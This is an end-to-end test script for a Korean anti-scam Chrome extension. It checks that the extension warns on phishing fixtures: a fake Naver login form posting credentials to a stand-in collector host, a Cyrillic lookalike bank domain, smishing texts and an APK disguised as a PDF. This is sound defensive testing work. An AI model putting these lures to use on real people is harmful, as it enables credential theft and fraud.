/**
 * 실제 크롬에 빌드한 확장을 올려 처음부터 끝까지 확인한다 (사람이 크롬을 열지 않아도 됨).
 *
 *   1) VITE_E2E=1 npm run build  (.output/chrome-mv3, API 주소는 VITE_API_BASE 기본값 http://localhost:8000.
 *                                 VITE_E2E=1이면 시험용 장터 주소를 알아보는 빌드가 된다)
 *   2) cd ../backend; uv run uvicorn app.main:app --port 8000
 *   3) node scripts/e2e.mjs      (크롬 경로는 CHROME 환경 변수로 바꿀 수 있음)
 *
 * 크롬 137부터 --load-extension이 막혀서, 개발자 도구 프로토콜(CDP)의 Extensions.loadUnpacked로 올린다.
 * 확인하는 것:
 *   - 설치하면 안내 화면(welcome.html)이 열린다
 *   - '내 AI 키' 설정 화면(options.html)이 열리고, 키가 없으면 '연결 안 됨'으로 보인다
 *   - 가짜 도메인(naevr-login.localhost: *.localhost는 이 컴퓨터로 연결됨)에 들어가면 경고창이 뜬다
 *   - 키릴 문자로 흉내 낸 도메인(xn--kkobank-2fgb.localhost)에서도 경고창이 뜬다
 *   - '가짜 로그인 화면 찾기'가 꺼져 있으면 주소가 멀쩡한 가짜 로그인 화면에 조용하고, 켜면 경고창이 뜬다
 *   - 팝업에 사칭 메시지를 넣고 검사하면 서버 판정이 '주의' 이상으로 나온다
 *   - 중고거래 게시글(시험용 장터 listing.localhost)에 "이 거래 검사" 버튼이 뜨고, 누르면 결과 창이 뜬다
 *   - 검사들이 검사 기록에 남는다 (URL은 호스트만)
 */
import { spawn } from 'node:child_process';
import { createServer } from 'node:http';
import { createReadStream, existsSync, mkdtempSync, rmSync, statSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';

const CHROME =
  process.env.CHROME ??
  {
    win32: 'C:/Program Files/Google/Chrome/Application/chrome.exe',
    darwin: '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome',
  }[process.platform] ??
  'google-chrome';
const API = process.env.API_BASE ?? 'http://localhost:8000';
// 팝업에 넣을 메시지. 화면 확인용으로 바꿔 넣을 수 있다 (판정이 '주의' 이상인 메시지여야 통과)
const POPUP_TEXT = process.env.E2E_POPUP_TEXT ?? '엄마 나 폰 고장나서 이 번호로 연락해 010-1234-5678 급하게 100만원만 보내줘';
const EXT = resolve('.output/chrome-mv3');
const PORT = 9333;
const PAGE_PORT = 8769;
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

const failures = [];
function check(name, ok, detail = '') {
  console.log(`${ok ? 'ok  ' : 'FAIL'} ${name}${detail ? ` (${detail})` : ''}`);
  if (!ok) failures.push(name);
}

// 로그인 화면처럼 생긴 빈 페이지
// 중고거래 게시글처럼 생긴 페이지 (중고나라·당근처럼 schema.org 상품 정보를 넣는다)
const LISTING = `<!doctype html><html lang="ko"><head>
<script type="application/ld+json">${JSON.stringify({
  '@context': 'https://schema.org',
  '@type': 'Product',
  name: '아이폰 16 프로 미개봉 급처',
  description: '지방이라 택배만 가능해요 입금하시면 오늘 바로 발송합니다 카톡 아이디 sell0912 로 연락주세요',
  offers: { '@type': 'Offer', price: '600000.0', priceCurrency: 'KRW' },
})}</script>
</head><body><main><h1>아이폰 16 프로 미개봉 급처</h1>
<p>지방이라 택배만 가능해요 입금하시면 오늘 바로 발송합니다 카톡 아이디 sell0912 로 연락주세요</p></main></body></html>`;

// 해킹된 꽃집 사이트에 심은 가짜 네이버 로그인 화면. 로그인 칸은 1초 뒤에 그린다 (늦게 그리는 사이트 흉내)
const FAKE_LOGIN = `<!doctype html><html lang="ko"><head><title>네이버 : 로그인</title></head><body><script>
setTimeout(() => { document.body.innerHTML = '<form action="https://collect.example.top/x"><input name="id"><input type="password"></form>'; }, 1000);
</script></body></html>`;

/** 압축하지 않은 ZIP. 앱 설치 파일 흉내에 쓴다 */
function zip(name, data) {
  const local = Buffer.alloc(30);
  local.writeUInt32LE(0x04034b50, 0);
  local.writeUInt32LE(data.length, 18);
  local.writeUInt32LE(data.length, 22);
  local.writeUInt16LE(name.length, 26);
  const dir = Buffer.alloc(46);
  dir.writeUInt32LE(0x02014b50, 0);
  dir.writeUInt32LE(data.length, 20);
  dir.writeUInt32LE(data.length, 24);
  dir.writeUInt16LE(name.length, 28);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(1, 10);
  end.writeUInt32LE(dir.length + name.length, 12);
  end.writeUInt32LE(local.length + name.length + data.length, 16);
  return Buffer.concat([local, Buffer.from(name), data, dir, Buffer.from(name), end]);
}

// 사진 검사용 '캡처': 문자 화면과 QR(https://naevr-login.localhost/, lib/ocr-text.test.ts와 같은 그림)
const QR_ROWS =
  '1fcfe7f 1046b41 175025d 174b65d 174ee5d 1047741 1fd557f 10900 1df0fc4 1f091c1 8c4947 131db12 1fe7bcb a0d1c9 10f50e7 ea2b12 1553bf8 1131b 1fd9b5b 105bf1b 175f9fa 1745b3c 1750d91 1056d1a 1fd5b23'.split(' ');
const QR_RECTS = QR_ROWS.flatMap((row, r) =>
  [...parseInt(row, 16).toString(2).padStart(25, '0')].map((b, c) => (b === '1' ? `<rect x="${c}" y="${r}" width="1" height="1"/>` : '')),
).join('');
const CAPTURE = `<!doctype html><html lang="ko"><body style="margin:0;padding:24px;background:#b2c7d9;font:17px 'Malgun Gothic','Noto Sans CJK KR',sans-serif">
<div style="background:#fff;border-radius:10px;padding:12px;width:340px;line-height:1.5">[경찰청] 교통법규 위반 벌금 미납 고지 확인 https://police-fine.top 문의 010-1234-5678</div>
<svg width="198" height="198" viewBox="-4 -4 33 33" shape-rendering="crispEdges" style="background:#fff;margin-top:24px;display:block">${QR_RECTS}</svg></body></html>`;

// 녹음 받아쓰기는 모델(77MB)이 있을 때만 본다: E2E_SPEECH=<모델 폴더>;<녹음.wav>, 빌드는 VITE_MODEL_HOST=http://127.0.0.1:<PAGE_PORT>/
const [SPEECH_MODELS, SPEECH_WAV] = (process.env.E2E_SPEECH ?? '').split(';');

const page = createServer((req, res) => {
  if (req.url?.startsWith('/onnx-community/')) {
    const file = SPEECH_MODELS && join(SPEECH_MODELS, req.url.split('?')[0].replace(/\/resolve\/[0-9a-f]+\//, '/'));
    const found = file && existsSync(file);
    res.writeHead(found ? 200 : 404, { 'Access-Control-Allow-Origin': '*', ...(found && { 'Content-Length': statSync(file).size }) });
    return found ? createReadStream(file).pipe(res) : res.end();
  }
  res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
  if (req.url?.startsWith('/capture')) return res.end(CAPTURE);
  if (req.url?.startsWith('/products/')) return res.end(LISTING);
  if (req.url?.startsWith('/files/')) return res.end(FAKE_LOGIN);
  if (req.url?.startsWith('/copied/')) {
    const links = Array.from({ length: 12 }, (_, i) => `<a href="https://www.kbstar.com/m${i}">메뉴</a>`).join('');
    return res.end(`<!doctype html><html lang="ko"><head><title>로그인</title></head><body>${links}<form><input type="password"></form></body></html>`);
  }
  if (req.url?.startsWith('/member/')) return res.end(FAKE_LOGIN.replace('네이버 : 로그인', '우리동네 꽃집 - 로그인'));
  res.end('<!doctype html><html lang="ko"><body><h2>로그인</h2><input placeholder="아이디"></body></html>');
}).listen(PAGE_PORT, '127.0.0.1');

if (await fetch(`http://127.0.0.1:${PORT}/json/version`).then(() => true).catch(() => false)) {
  console.error(`포트 ${PORT}을 이미 다른 브라우저가 쓰고 있습니다. 그 브라우저를 닫고 다시 돌리세요.`);
  process.exit(2);
}

const profile = mkdtempSync(join(tmpdir(), 'scam-shield-e2e-'));
const chrome = spawn(CHROME, [
  '--headless=new',
  '--disable-gpu',
  `--remote-debugging-port=${PORT}`,
  '--enable-unsafe-extension-debugging',
  `--user-data-dir=${profile}`,
  '--window-size=1280,800',
  // GitHub Actions 우분투 러너는 크롬 샌드박스를 쓸 수 없다
  ...(process.env.CI ? ['--no-sandbox'] : []),
  'about:blank',
]);

try {
  let apiUp = false;
  for (let i = 0; i < 40 && !apiUp; i++) {
    apiUp = await fetch(`${API}/health`).then((r) => r.ok).catch(() => false);
    if (!apiUp) await sleep(500);
  }
  if (!apiUp) throw new Error(`API 서버(${API})가 응답하지 않습니다`);

  // CI 러너는 처음 뜰 때 10초 넘게 걸리기도 하므로 30초까지 기다린다
  let version;
  for (let i = 0; i < 120 && !version?.webSocketDebuggerUrl; i++) {
    version = await fetch(`http://127.0.0.1:${PORT}/json/version`).then((r) => r.json()).catch(() => undefined);
    if (!version?.webSocketDebuggerUrl) await sleep(250);
  }
  if (!version?.webSocketDebuggerUrl) throw new Error(`브라우저가 30초 안에 뜨지 않았습니다: ${CHROME}`);
  const ws = new WebSocket(version.webSocketDebuggerUrl);
  await new Promise((r) => ws.addEventListener('open', r));
  let seq = 0;
  const waiting = new Map();
  ws.addEventListener('message', (e) => {
    const m = JSON.parse(e.data);
    if (m.id && waiting.has(m.id)) {
      waiting.get(m.id)(m);
      waiting.delete(m.id);
    }
  });
  const post = (method, params, sessionId) =>
    new Promise((r) => {
      const id = ++seq;
      waiting.set(id, r);
      ws.send(JSON.stringify({ id, method, params, sessionId }));
    });
  const send = async (method, params = {}, sessionId) => {
    // 뒤에 가려진 탭은 새로 그리지 않아 화면 찍기가 끝나지 않을 때가 있다
    if (method === 'Page.captureScreenshot') await post('Page.bringToFront', {}, sessionId);
    return post(method, params, sessionId);
  };
  const open = async (url) => {
    const { result } = await send('Target.createTarget', { url });
    const { result: a } = await send('Target.attachToTarget', { targetId: result.targetId, flatten: true });
    return a.sessionId;
  };
  // 화면 사진은 밝은 화면으로 찍는다 (어두운 화면은 팝업 결과만 따로 찍음)
  const light = (session) =>
    send('Emulation.setEmulatedMedia', { features: [{ name: 'prefers-color-scheme', value: 'light' }] }, session);
  const evaluate = async (session, expression) =>
    (await send('Runtime.evaluate', { expression, returnByValue: true, awaitPromise: true }, session)).result?.result
      ?.value;

  const loaded = await send('Extensions.loadUnpacked', { path: EXT });
  const extId = loaded.result?.id;
  check('확장 올리기', Boolean(extId), loaded.error?.message);
  let welcome = false;
  for (let i = 0; i < 20 && !welcome; i++) {
    await sleep(500);
    const pages = (await send('Target.getTargets')).result.targetInfos.map((t) => t.url);
    welcome = pages.some((u) => u.endsWith('/welcome.html'));
  }
  check('설치 안내 화면이 열림', welcome);
  if (process.env.E2E_SHOTS) {
    const w = await open(`chrome-extension://${extId}/welcome.html`);
    await light(w);
    await sleep(800);
    await send('Emulation.setDeviceMetricsOverride', { width: 1000, height: 900, deviceScaleFactor: 1, mobile: false }, w);
    const s = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, w);
    writeFileSync('e2e-welcome.png', Buffer.from(s.result.data, 'base64'));
  }

  const options = await open(`chrome-extension://${extId}/options.html`);
  let optionsText = '';
  for (let i = 0; i < 20 && !optionsText.includes('연결 안 됨'); i++) {
    await sleep(300);
    optionsText = (await evaluate(options, 'document.body.innerText')) ?? '';
  }
  check('내 AI 키 설정 화면', optionsText.includes('내 AI 키 연결') && optionsText.includes('연결 안 됨'));
  if (process.env.E2E_SHOTS) {
    await light(options);
    await send('Emulation.setDeviceMetricsOverride', { width: 1000, height: 900, deviceScaleFactor: 1, mobile: false }, options);
    const o = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, options);
    writeFileSync('e2e-options.png', Buffer.from(o.result.data, 'base64'));
    await send('Emulation.setEmulatedMedia', { features: [{ name: 'prefers-color-scheme', value: 'dark' }] }, options);
    await sleep(200);
    const od = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, options);
    writeFileSync('e2e-options-dark.png', Buffer.from(od.result.data, 'base64'));
  }

  const site = await open(`http://naevr-login.localhost:${PAGE_PORT}/`);
  let warned = false;
  for (let i = 0; i < 20 && !warned; i++) {
    await sleep(500);
    warned = await evaluate(site, "!!document.getElementById('scam-shield-root')");
  }
  check('가짜 도메인에서 경고창', warned);
  await light(site);
  await sleep(400); // 경고창이 나타나는 효과(0.18초)가 끝난 뒤 찍는다
  const shot = await send('Page.captureScreenshot', { format: 'png' }, site);
  writeFileSync('e2e-warning.png', Buffer.from(shot.result.data, 'base64'));

  // 키릴 문자로 흉내 낸 주소(kаkаobank, 'а'는 키릴). 크롬은 xn--로 바꿔서 확장에 넘긴다
  const lookalike = await open(`http://xn--kkobank-2fgb.localhost:${PAGE_PORT}/`);
  let warnedLookalike = false;
  for (let i = 0; i < 20 && !warnedLookalike; i++) {
    await sleep(500);
    warnedLookalike = await evaluate(lookalike, "!!document.getElementById('scam-shield-root')");
  }
  check('다른 나라 글자로 흉내 낸 도메인에서 경고창', warnedLookalike);

  // 주소는 멀쩡한 사이트의 가짜 로그인 화면. 기본은 꺼짐이라 조용해야 한다
  const warnedWithin = async (path, seconds) => {
    const s = await open(`http://flower-shop.localhost:${PAGE_PORT}${path}`);
    for (let i = 0; i < seconds * 2; i++) {
      await sleep(500);
      if (await evaluate(s, "!!document.getElementById('scam-shield-root')")) return s;
    }
    return null;
  };
  check('가짜 로그인 화면 찾기: 꺼져 있으면 조용함', !(await warnedWithin('/files/naver/login.html?t=secret', 8)));
  await evaluate(
    options,
    "chrome.storage.local.get('settings').then((r) => chrome.storage.local.set({ settings: { ...r.settings, pageCheck: true } }))",
  );
  const fakeLogin = await warnedWithin('/files/naver/login.html?t=secret', 12);
  check('가짜 로그인 화면 찾기: 켜면 경고창', Boolean(fakeLogin));
  if (process.env.E2E_SHOTS && fakeLogin) {
    await light(fakeLogin);
    await sleep(400);
    const f = await send('Page.captureScreenshot', { format: 'png' }, fakeLogin);
    writeFileSync('e2e-fake-login.png', Buffer.from(f.result.data, 'base64'));
  }
  check('가짜 로그인 화면 찾기: 정상 로그인 화면은 조용함', !(await warnedWithin('/member/login', 8)));

  check('가짜 로그인 화면 찾기: 공식 화면을 베낀 화면에서 경고창', Boolean(await warnedWithin('/copied/login', 12)));

  // 중고거래 게시글: 오른쪽 아래 "이 거래 검사" 버튼을 누르면 결과 창이 뜬다
  // 실제 장터 도메인을 이 컴퓨터로 돌리면 크롬이 막으므로, VITE_E2E=1 빌드에만 있는 시험용 장터 주소를 쓴다
  const listing = await open(`http://listing.localhost:${PAGE_PORT}/products/123456789`);
  let tradeButton = false;
  for (let i = 0; i < 20 && !tradeButton; i++) {
    await sleep(500);
    tradeButton = await evaluate(listing, "!!document.getElementById('scam-shield-trade')");
  }
  check('중고거래 게시글에 검사 버튼', tradeButton, tradeButton ? '' : await evaluate(listing, 'location.href + " | " + document.title'));
  await send('Emulation.setDeviceMetricsOverride', { width: 1280, height: 800, deviceScaleFactor: 1, mobile: false }, listing);
  for (const type of ['mousePressed', 'mouseReleased']) {
    // 버튼은 닫힌 shadow DOM 안에 있어 좌표로 누른다 (오른쪽 16px, 숨기기 버튼 32px 왼쪽,
    // 바닥에서 88px 위: 장터의 '구매하기' 막대를 가리지 않게 올림, lib/ui.ts TRADE_STYLE)
    await send('Input.dispatchMouseEvent', { type, x: 1180, y: 800 - 88 - 18, button: 'left', clickCount: 1 }, listing);
  }
  let tradeResult = false;
  for (let i = 0; i < 30 && !tradeResult; i++) {
    await sleep(500);
    tradeResult = await evaluate(listing, "!!document.getElementById('scam-shield-root')");
  }
  check('버튼을 누르면 결과 창', tradeResult);
  if (process.env.E2E_SHOTS) {
    await light(listing);
    const t = await send('Page.captureScreenshot', { format: 'png' }, listing);
    writeFileSync('e2e-trade.png', Buffer.from(t.result.data, 'base64'));
  }

  const popup = await open(`chrome-extension://${extId}/popup.html`);
  await light(popup);
  await sleep(1000);
  await evaluate(
    popup,
    `(() => {
      const ta = document.querySelector('textarea');
      const set = Object.getOwnPropertyDescriptor(HTMLTextAreaElement.prototype, 'value').set;
      set.call(ta, ${JSON.stringify(POPUP_TEXT)});
      ta.dispatchEvent(new Event('input', { bubbles: true }));
    })()`,
  );
  await sleep(300);
  await evaluate(popup, "[...document.querySelectorAll('button')].find(b => b.textContent.includes('사기 의심 검사')).click()");
  let verdict = '';
  for (let i = 0; i < 30 && !verdict; i++) {
    await sleep(500);
    verdict = await evaluate(popup, "document.querySelector('.result strong')?.textContent ?? ''");
  }
  check('팝업 메시지 검사', /위험도 높음|주의 필요/.test(verdict), verdict || '결과 없음');
  if (process.env.E2E_SHOTS) {
    await send('Emulation.setDeviceMetricsOverride', { width: 400, height: 900, deviceScaleFactor: 1, mobile: false }, popup);
    const r = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, popup);
    writeFileSync('e2e-popup-result.png', Buffer.from(r.result.data, 'base64'));
    // 어두운 화면 설정에서도 확인한다
    await send('Emulation.setEmulatedMedia', { features: [{ name: 'prefers-color-scheme', value: 'dark' }] }, popup);
    await sleep(200);
    const d = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, popup);
    writeFileSync('e2e-popup-result-dark.png', Buffer.from(d.result.data, 'base64'));
    await light(popup);
  }

  // 파일 검사: 이름을 꾸민 앱 설치 파일은 위험, 보통 글 파일은 조용함
  const filePage = await open(`chrome-extension://${extId}/file.html`);
  await light(filePage);
  await sleep(800);
  const checkFile = async (name, data) => {
    const path = join(profile, name);
    writeFileSync(path, data);
    const { result: doc } = await send('DOM.getDocument', {}, filePage);
    const { result: input } = await send('DOM.querySelector', { nodeId: doc.root.nodeId, selector: 'input[type=file]' }, filePage);
    await send('DOM.setFileInputFiles', { files: [path], nodeId: input.nodeId }, filePage);
    for (let i = 0; i < 40; i++) {
      await sleep(250);
      const done = await evaluate(
        filePage,
        `document.querySelector('.picked .name')?.textContent === ${JSON.stringify(name)} && (document.querySelector('.verdict-card h2, .error')?.textContent ?? '')`,
      );
      if (done) return done;
    }
    return '결과 없음';
  };
  const apkVerdict = await checkFile('청첩장.pdf.apk', zip('AndroidManifest.xml', Buffer.from('broken')));
  check('파일 검사: 문서로 꾸민 앱 설치 파일', apkVerdict.includes('위험도 높음'), apkVerdict);
  if (process.env.E2E_SHOTS) {
    await send('Emulation.setDeviceMetricsOverride', { width: 1000, height: 900, deviceScaleFactor: 1, mobile: false }, filePage);
    const fs = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, filePage);
    writeFileSync('e2e-file.png', Buffer.from(fs.result.data, 'base64'));
  }
  const txtVerdict = await checkFile('회의록.txt', Buffer.from('회의록'));
  check('파일 검사: 보통 파일은 특이사항 없음', txtVerdict.includes('특이사항 없음'), txtVerdict);

  // 사진 검사: 글자와 QR을 확장 안에서 읽고, 버튼을 눌러야 검사한다
  const chat = await open(`http://127.0.0.1:${PAGE_PORT}/capture`);
  await send('Emulation.setDeviceMetricsOverride', { width: 420, height: 420, deviceScaleFactor: 2, mobile: false }, chat);
  await sleep(800);
  const captured = await send('Page.captureScreenshot', { format: 'png' }, chat);
  const capturePath = join(profile, '캡처.png');
  writeFileSync(capturePath, Buffer.from(captured.result.data, 'base64'));
  const { result: doc2 } = await send('DOM.getDocument', {}, filePage);
  const { result: input2 } = await send('DOM.querySelector', { nodeId: doc2.root.nodeId, selector: 'input[type=file]' }, filePage);
  await send('DOM.setFileInputFiles', { files: [capturePath], nodeId: input2.nodeId }, filePage);
  let readText = '';
  for (let i = 0; i < 120 && !readText; i++) {
    await sleep(500);
    readText = (await evaluate(filePage, "document.querySelector('.error')?.textContent ?? document.querySelector('#read-text')?.value ?? ''")) ?? '';
  }
  check('사진 검사: 한글과 링크를 읽음', readText.includes('교통법규') && readText.includes('police-fine.top'), readText.replace(/\n/g, ' / '));
  const qrText = (await evaluate(filePage, "document.querySelector('.qr span')?.textContent")) ?? '';
  check('사진 검사: QR 주소를 읽음', qrText === 'https://naevr-login.localhost/', qrText);
  check('사진 검사: 누르기 전에는 검사하지 않음', (await evaluate(filePage, "document.querySelectorAll('.verdict-card').length")) === 0);
  await evaluate(filePage, "document.querySelector('.check-read').click()");
  let cards = [];
  for (let i = 0; i < 40 && cards.length < 2; i++) {
    await sleep(500);
    cards = (await evaluate(filePage, "[...document.querySelectorAll('.verdict-card')].map((c) => c.querySelector('.card-title').textContent + ' ' + c.querySelector('h2').textContent)")) ?? [];
  }
  check('사진 검사: 글과 QR 모두 경고', cards.length === 2 && cards.every((c) => !c.includes('특이사항 없음')), cards.join(', '));
  if (process.env.E2E_SHOTS) {
    const im = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, filePage);
    writeFileSync('e2e-image.png', Buffer.from(im.result.data, 'base64'));
  }

  // 녹음 검사: 누르기 전에는 아무것도 내려받지 않는다
  const wavPath = SPEECH_WAV || join(profile, '통화.wav');
  if (!SPEECH_WAV) writeFileSync(wavPath, Buffer.from('RIFF0000WAVE'));
  const { result: doc3 } = await send('DOM.getDocument', {}, filePage);
  const { result: input3 } = await send('DOM.querySelector', { nodeId: doc3.root.nodeId, selector: 'input[type=file]' }, filePage);
  await send('DOM.setFileInputFiles', { files: [wavPath], nodeId: input3.nodeId }, filePage);
  await sleep(1500);
  const ask = await evaluate(filePage, "(document.querySelector('.listen')?.textContent ?? '') + '|' + crossOriginIsolated");
  const saved = await evaluate(filePage, "caches.keys().then((k) => k.length)");
  check('녹음 검사: 내려받기 전에 먼저 물어봄', ask.includes('내려받고') && ask.endsWith('true') && saved === 0, ask);
  if (SPEECH_WAV) {
    if (process.env.E2E_SHOTS) {
      const a = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, filePage);
      writeFileSync('e2e-voice-ask.png', Buffer.from(a.result.data, 'base64'));
    }
    const started = Date.now();
    await evaluate(filePage, "document.querySelector('.listen').click()");
    let heard = '';
    for (let i = 0; i < 180 && !heard; i++) {
      await sleep(500);
      heard = (await evaluate(filePage, "document.querySelector('.error')?.textContent ?? document.querySelector('#read-text')?.value ?? ''")) ?? '';
    }
    check('녹음 검사: 받아쓰기', heard.includes('계좌'), `${Math.round((Date.now() - started) / 1000)}초, ${heard}`);
    await evaluate(filePage, "document.querySelector('.check-read')?.click()");
    let voice = '';
    for (let i = 0; i < 40 && !voice; i++) {
      await sleep(500);
      voice = (await evaluate(filePage, "document.querySelector('.verdict-card h2')?.textContent ?? ''")) ?? '';
    }
    check('녹음 검사: 보이스피싱 경고', /위험도 높음|주의 필요/.test(voice), voice);
    if (process.env.E2E_SHOTS) {
      const vs = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, filePage);
      writeFileSync('e2e-voice.png', Buffer.from(vs.result.data, 'base64'));
    }
  }

  const history = await evaluate(popup, "chrome.storage.local.get('history').then((r) => r.history ?? [])");
  const kinds = (history ?? []).map((h) => `${h.kind}:${h.label}`);
  check(
    '검사 기록 (URL은 호스트만)',
    kinds.some((k) => k === 'url:naevr-login.localhost') && kinds.some((k) => k.startsWith('text:')),
    kinds.join(', '),
  );
  if (process.env.E2E_SHOTS) {
    // 화면 확인용: 기록을 펼친 팝업
    await send('Page.reload', {}, popup);
    await sleep(800);
    await evaluate(popup, "document.querySelector('details.history')?.setAttribute('open', '')");
    await send('Emulation.setDeviceMetricsOverride', { width: 400, height: 900, deviceScaleFactor: 1, mobile: false }, popup);
    const p = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, popup);
    writeFileSync('e2e-popup.png', Buffer.from(p.result.data, 'base64'));

    // 디자인 확인용: 안전한 메시지 결과를 큰 글씨 모드로
    await evaluate(popup, "chrome.storage.local.get('settings').then((r) => chrome.storage.local.set({ settings: { ...r.settings, largeText: true } }))");
    await send('Page.reload', {}, popup);
    await sleep(800);
    await evaluate(
      popup,
      `(() => {
        const ta = document.querySelector('textarea');
        Object.getOwnPropertyDescriptor(HTMLTextAreaElement.prototype, 'value').set.call(ta, '엄마 오늘 저녁 7시에 들어갈게 밥 먹고 갈게');
        ta.dispatchEvent(new Event('input', { bubbles: true }));
      })()`,
    );
    await sleep(300);
    await evaluate(popup, "[...document.querySelectorAll('button')].find(b => b.textContent.includes('사기 의심 검사')).click()");
    for (let i = 0; i < 30; i++) {
      await sleep(500);
      if (await evaluate(popup, "!!document.querySelector('.result strong')")) break;
    }
    const big = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, popup);
    writeFileSync('e2e-popup-large-low.png', Buffer.from(big.result.data, 'base64'));

    // 어두운 화면의 경고창
    await send('Emulation.setEmulatedMedia', { features: [{ name: 'prefers-color-scheme', value: 'dark' }] }, site);
    await sleep(200);
    const wd = await send('Page.captureScreenshot', { format: 'png' }, site);
    writeFileSync('e2e-warning-dark.png', Buffer.from(wd.result.data, 'base64'));
  }

  // Edge는 실행 프로세스를 끝내도 브라우저가 남으므로 프로토콜로 먼저 닫는다
  await Promise.race([send('Browser.close'), sleep(3000)]);
  ws.close();
} finally {
  const exited = new Promise((r) => chrome.once('exit', r));
  chrome.kill();
  page.close();
  await Promise.race([exited, sleep(5000)]);
  try {
    rmSync(profile, { recursive: true, force: true, maxRetries: 10, retryDelay: 300 });
  } catch {
    // Edge는 자식 프로세스가 잠시 파일을 붙잡고 있다. 임시 폴더라 남아도 검사 결과에는 영향이 없다
    console.warn(`임시 프로필을 지우지 못했습니다: ${profile}`);
  }
}

console.log(failures.length ? `\n실패 ${failures.length}건` : '\n모두 통과 (경고창 화면: e2e-warning.png)');
process.exit(failures.length ? 1 : 0);
